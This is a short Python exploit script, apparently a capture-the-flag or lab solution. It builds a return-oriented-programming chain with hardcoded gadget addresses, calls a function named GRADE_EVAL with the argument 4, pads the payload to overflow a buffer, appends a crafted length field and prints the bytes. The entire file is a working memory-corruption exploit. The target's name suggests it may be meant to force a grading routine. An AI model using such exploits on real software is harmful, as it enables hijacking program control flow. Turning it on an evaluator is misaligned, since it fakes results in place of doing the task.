import struct
import sys


def p64(value):
    return struct.pack("<Q", value)


RET = 0x4018A4
POP_RDI = 0x4018A3 
GRADE_EVAL = 0x401677
LEN = 0xA8

chain = p64(RET)
chain += p64(POP_RDI)
chain += p64(4)
chain += p64(GRADE_EVAL)
chain += p64(0)

payload = chain.ljust(0x100, b"B")  
payload += struct.pack("<i", LEN)  
payload += b"\n"

sys.stdout.buffer.write(payload)
